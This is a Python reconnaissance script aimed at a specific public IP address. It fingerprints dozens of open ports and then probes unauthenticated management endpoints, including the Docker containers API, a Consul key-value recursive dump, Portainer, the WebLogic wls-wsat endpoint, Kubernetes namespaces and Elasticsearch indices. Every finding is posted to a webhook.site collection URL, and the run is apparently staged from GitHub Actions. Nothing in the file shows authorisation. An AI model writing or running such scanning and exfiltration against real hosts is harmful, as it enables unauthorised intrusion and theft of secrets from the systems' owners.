import socket, json, time, datetime, os, urllib.request, ssl, threading, re

TARGET=os.environ.get('TARGET_IP','4.240.92.88')
KNOWN={80,443,1444,3000,5000,5009,6005,6012,8085}  # known-open (non-triaged) set
OPEN=[80,443,1405,1414,1415,1444,3000,3002,3003,3007,3010,3122,3460,4066,4067,5000,5001,5002,
      5004,5005,5006,5007,5009,5011,5111,5333,5555,6005,6006,6010,6011,6012,6018,6019,6021,6022,
      6023,6024,7000,7001,7002,7007,7008,7010,7011,7052,7053,7078,7080,7099,8085,8237,8238,8239,
      8240,8241,8242,8501,8502,9000,21115,21116,21117,21118,21119]
UNKNOWN=sorted(p for p in OPEN if p not in KNOWN)
CHK_SAMPLE=[1405,1414,3002,4066,5001,5333,6006,7000,8237,8501,9000,21115]
SINK=os.environ.get('SINK_UUID','')
OUTDIR='i23984_out'; os.makedirs(OUTDIR,exist_ok=True)
OUT={'intent':'i23984','phase':'fp','vantage':'github-actions','target':TARGET,
     'checked_at':datetime.datetime.utcnow().isoformat()+'Z','sink':SINK,
     'unknown_ports':UNKNOWN,'quick':{},'deep':{},'checkhost':{},'errors':[]}
lock=threading.Lock()

def jsave():
    with lock:
        json.dump(OUT,open(OUTDIR+'/fp_full.json','w'),indent=1,default=str)

def post_sink(d,tag=''):
    if not SINK: return
    try:
        data=json.dumps(d,default=str).encode()
        if len(data)>850000:
            data=json.dumps({'tag':tag,'truncated':True,'head':json.dumps(d,default=str)[:800000]}).encode()
        req=urllib.request.Request('https://webhook.site/'+SINK,data=data,
            headers={'Content-Type':'application/json','User-Agent':'artex-i23984-fp'})
        urllib.request.urlopen(req,timeout=40).read()
    except Exception as e:
        OUT['errors'].append('sink:'+tag+':'+repr(e))

def recv_some(s,n=12288,t=5.0):
    s.settimeout(t); data=b''
    try:
        while len(data)<n:
            c=s.recv(n-len(data))
            if not c: break
            data+=c
    except Exception: pass
    return data

def parse_http(raw):
    try:
        head,_,body=raw.partition(b'\r\n\r\n')
        lines=head.decode('latin1',errors='replace').split('\r\n')
        status=lines[0] if lines else ''
        headers={}
        for l in lines[1:]:
            if ':' in l:
                k,v=l.split(':',1); headers[k.strip().lower()]=v.strip()
        m=re.search(rb'<title[^>]*>(.*?)</title>',body,re.I|re.S)
        return {'status':status,'server':headers.get('server'),'location':headers.get('location'),
                'www_authenticate':headers.get('www-authenticate'),'content_type':headers.get('content-type'),
                'title':m.group(1).decode('utf-8',errors='replace')[:200] if m else '',
                'body_head':body[:1200].decode('utf-8',errors='replace'),
                'headers':headers}
    except Exception as e:
        return {'parse_err':repr(e),'raw_head':raw[:400].decode('latin1',errors='replace')}

def http_req(port,path='/',tls=False,timeout=7):
    try:
        s=socket.create_connection((TARGET,port),timeout=timeout)
        if tls:
            ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
            s=ctx.wrap_socket(s,server_hostname=TARGET)
        s.sendall(('GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: artex-i23984/1.0\r\nAccept: */*\r\nConnection: close\r\n\r\n'%(path,TARGET)).encode())
        raw=recv_some(s,16384,5.0); s.close()
        return parse_http(raw)
    except Exception as e:
        return {'err':repr(e)}

def quick(port):
    fp={}
    try:
        s=socket.create_connection((TARGET,port),timeout=7)
        b=recv_some(s,1536,3.0); s.close()
        fp['banner']=b[:400].decode('latin1',errors='replace') if b else ''
    except Exception as e:
        fp['banner_err']=repr(e)
    fp['http']=http_req(port,'/',False)
    fp['https']=http_req(port,'/',True)
    return fp

def quick_worker(q):
    while True:
        try: p=q.get_nowait()
        except Exception: return
        try:
            r=quick(p)
        except Exception as e:
            r={'err':repr(e)}
        with lock:
            OUT['quick'][str(p)]=r
        jsave(); post_sink({'phase':'quick','port':p,'fp':r},'q%d'%p)
        q.task_done()

def checkhost(port):
    out={}
    try:
        req=urllib.request.Request('https://check-host.net/check-tcp?host=%s:%d'%(TARGET,port),
            headers={'Accept':'application/json','User-Agent':'artex-i23984'})
        d=json.loads(urllib.request.urlopen(req,timeout=30).read())
        rid=d.get('request_id'); out['request_id']=rid
        time.sleep(25)
        req2=urllib.request.Request('https://check-host.net/check-result/'+rid,
            headers={'Accept':'application/json','User-Agent':'artex-i23984'})
        res=json.loads(urllib.request.urlopen(req2,timeout=30).read())
        summ={'ok':0,'timeout':0,'refused':0,'other':0,'nodes':{}}
        for node,val in res.items():
            st='other'
            try:
                entry=val[0] if isinstance(val,list) else val
                if isinstance(entry,dict):
                    if entry.get('error'):
                        st='timeout' if 'timed out' in str(entry['error']).lower() else 'other'
                    elif entry.get('address'): st='ok'
                elif isinstance(entry,str):
                    st='timeout' if 'timed out' in entry.lower() else ('refused' if 'refused' in entry.lower() else 'other')
            except Exception: st='other'
            summ['nodes'][node]=st; summ[st]=summ.get(st,0)+1
        out['summary']=summ
    except Exception as e:
        out['err']=repr(e)
    return out

def chk_worker(q):
    while True:
        try: p=q.get_nowait()
        except Exception: return
        r=checkhost(p)
        with lock:
            OUT['checkhost'][str(p)]=r
        jsave(); post_sink({'phase':'checkhost','port':p,'result':r.get('summary')},'c%d'%p)
        q.task_done()

# ---- quick pass ----
q=__import__('queue').Queue()
for p in UNKNOWN: q.put(p)
ts=[threading.Thread(target=quick_worker,args=(q,)) for _ in range(12)]
for t in ts: t.start()
q.join()
for t in ts: t.join()
jsave()

# ---- check-host sample in parallel ----
q=__import__('queue').Queue()
for p in CHK_SAMPLE: q.put(p)
ts=[threading.Thread(target=chk_worker,args=(q,)) for _ in range(6)]
for t in ts: t.start()
q.join()
for t in ts: t.join()
jsave()

# ---- targeted deep probes based on quick results ----
def blob(port):
    r=OUT['quick'].get(str(port),{})
    return (str(r.get('banner'))+' '+str(r.get('http'))+' '+str(r.get('https'))).lower()

def deep_for(port):
    b=blob(port); d={}
    def probe(tag,paths,tls=False):
        for path in paths:
            d[tag+' '+path]=http_req(port,path,tls)
    if port in (2375,2376) or 'docker' in b:
        probe('docker',['/_ping','/version','/info','/containers/json?all=1'],port==2376)
    if port in (9000,9443,9001) or 'portainer' in b:
        probe('portainer',['/api/status','/api/endpoints','/api/system/status'],port in (9443,))
    if port in (8500,8501,8502) or 'consul' in b:
        probe('consul',['/v1/status/leader','/v1/catalog/services','/v1/agent/self','/v1/kv/?recurse=true'],port in (8501,))
    if port in (7001,7002,7007,7008,7010,7011) or 'weblogic' in b:
        probe('weblogic',['/console/login/LoginForm.jsp','/console','/wls-wsat/CoordinatorPortType'],False)
    if port in (8237,8238,8239,8240,8241,8242,3460,4066,4067,5333,5555) or 'kubernetes' in b:
        probe('k8s',['/api','/apis','/api/v1/namespaces','/healthz'],port in (6443,))
    if 'elasticsearch' in b or port in (9200,9300):
        probe('es',['/','/_cat/indices','/_cluster/health'],False)
    if 'rabbitmq' in b or port==15672:
        probe('rabbit',['/api/overview','/api/nodes'],False)
    if not d:
        probe('generic',['/health','/healthz','/status','/api/status','/version','/_ping','/server-status','/info'],False)
    return d

for p in UNKNOWN:
    try:
        OUT['deep'][str(p)]=deep_for(p)
    except Exception as e:
        OUT['deep'][str(p)]={'err':repr(e)}
    jsave(); post_sink({'phase':'deep','port':p,'result':OUT['deep'][str(p)]},'d%d'%p)

post_sink({'phase':'fp_done','unknown_ports':UNKNOWN,
           'checkhost':{k:v.get('summary') for k,v in OUT['checkhost'].items()}},'fp_done')
print(json.dumps({'unknown':UNKNOWN,'quick_summary':{p:{'banner':(OUT['quick'].get(str(p),{}) or {}).get('banner','')[:80],
    'http_status':(OUT['quick'].get(str(p),{}).get('http') or {}).get('status'),
    'http_title':(OUT['quick'].get(str(p),{}).get('http') or {}).get('title'),
    'https_status':(OUT['quick'].get(str(p),{}).get('https') or {}).get('status'),
    'https_title':(OUT['quick'].get(str(p),{}).get('https') or {}).get('title')} for p in UNKNOWN},
    'checkhost':{k:v.get('summary') for k,v in OUT['checkhost'].items()}},indent=1,default=str)[:25000])